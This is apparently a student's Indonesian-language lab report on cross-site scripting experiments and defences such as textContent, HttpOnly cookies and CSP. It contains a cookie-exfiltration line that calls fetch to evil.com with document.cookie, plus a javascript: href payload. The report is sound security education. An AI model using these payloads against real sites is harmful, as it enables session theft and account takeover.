**Experimen 1:Stored XSS Attack** <br>
Apa yang terjadi?<br>
komentar muncul.

**Eksperimen 2: Image Tag XSS** <br>
Kenapa ini bekerja padahal tidak ada tag script?<br>
Karena JavaScript tidak cuma bisa sieksekusi lewat script, tapi juga lewat event handler HTML.

**Eksperimen 3: Cookie Stealing Simulation** <br>
Cookie apa yang muncul di alert?
document.cookie = "sessionId=abc123xyz; path=/";
document.cookie = "username=JohnDoe; path=/";

 Jika attacker mengganti alert() dengan fetch('https://evil.com?cookie=' + document.cookie), apa yang akan terjadi?
 Cookie user akan terkirim ke server attacker tanpa disadari user.

**Eksperimen 4: DOM Manipulation** <br>
Apa yang berubah di halaman? <br>
Latar belakangnnya menjadi berwarna merah.

**Eksperimen 5: Versi Secure** <br>
Tidak ada alert, cookie tidak ada yang bocor,latar belakang tidak berubah, payload tampil sebagai teks biasa, komentar tetap muncul normal.

**Eksperimen 6: Bandingkan Kode** <br>
Versi secure tidak rentan terhadap serangan XSS karena input dari pengguna diperlakukan dan ditampilkan sebagai teks biasa, bukan sebagai kode HTML yang dapat dieksekusi oleh browser. Sebaliknya, pada versi vulnerable, penggunaan innerHTML menyebabkan input pengguna diproses sebagai HTML, sehingga script berbahaya yang disisipkan dapat dijalankan. Dengan memastikan input hanya ditampilkan sebagai teks, versi secure berhasil mencegah eksekusi kode berbahaya dan menutup celah XSS.<br>


## **Pertanyaan Refleksi**


**1. Mengapa <img onerror> bisa menjalankan JavaScript?**

Tag <img> memiliki atribut event handler seperti onerror yang akan dijalankan ketika terjadi kesalahan saat memuat gambar. Jika input pengguna tidak difilter, browser akan mengeksekusi kode JavaScript yang terdapat di dalam event handler tersebut.

**2. Apa perbedaan antara Stored XSS dan Reflected XSS dari perspektif attacker?**

Pada Stored XSS, payload berbahaya disimpan di server sehingga akan dieksekusi setiap kali halaman diakses oleh pengguna lain. Sementara itu, pada Reflected XSS, payload tidak disimpan dan hanya dieksekusi ketika korban mengakses URL atau request yang mengandung payload tersebut.

**3. Mengapa HttpOnly cookie penting dalam konteks XSS?**

Atribut HttpOnly mencegah cookie diakses melalui JavaScript. Dengan demikian, meskipun terjadi serangan XSS, session cookie tidak dapat dicuri menggunakan document.cookie, sehingga risiko pengambilalihan akun dapat dikurangi.

**4. Jika kamu perlu menampilkan rich text (dengan formatting), bagaimana caranya agar tetap aman?**

Untuk menampilkan rich text secara aman, input pengguna harus diproses menggunakan HTML sanitizer atau library terpercaya yang dapat memfilter elemen berbahaya. Selain itu, penerapan Content Security Policy (CSP) tetap diperlukan sebagai lapisan keamanan tambahan.

**5. Apa kegunaan Content Security Policy (CSP) header?**

Content Security Policy berfungsi sebagai lapisan pertahanan tambahan yang membatasi sumber dan jenis script yang boleh dijalankan oleh browser, sehingga dapat meminimalkan dampak serangan XSS meskipun sanitasi input gagal.

Payload XSS baru & alasan versi secure tetap aman

Payload:

<a href="javascript:alert('XSS via href')">Klik aku</a>


Mengapa versi secure tetap aman?
Versi secure menampilkan input pengguna sebagai teks biasa menggunakan textContent, sehingga HTML dan JavaScript tidak dieksekusi. Selain itu, penggunaan createElement memastikan elemen dibuat secara aman tanpa memproses string mentah sebagai HTML, dan penerapan CSP membatasi eksekusi script berbahaya.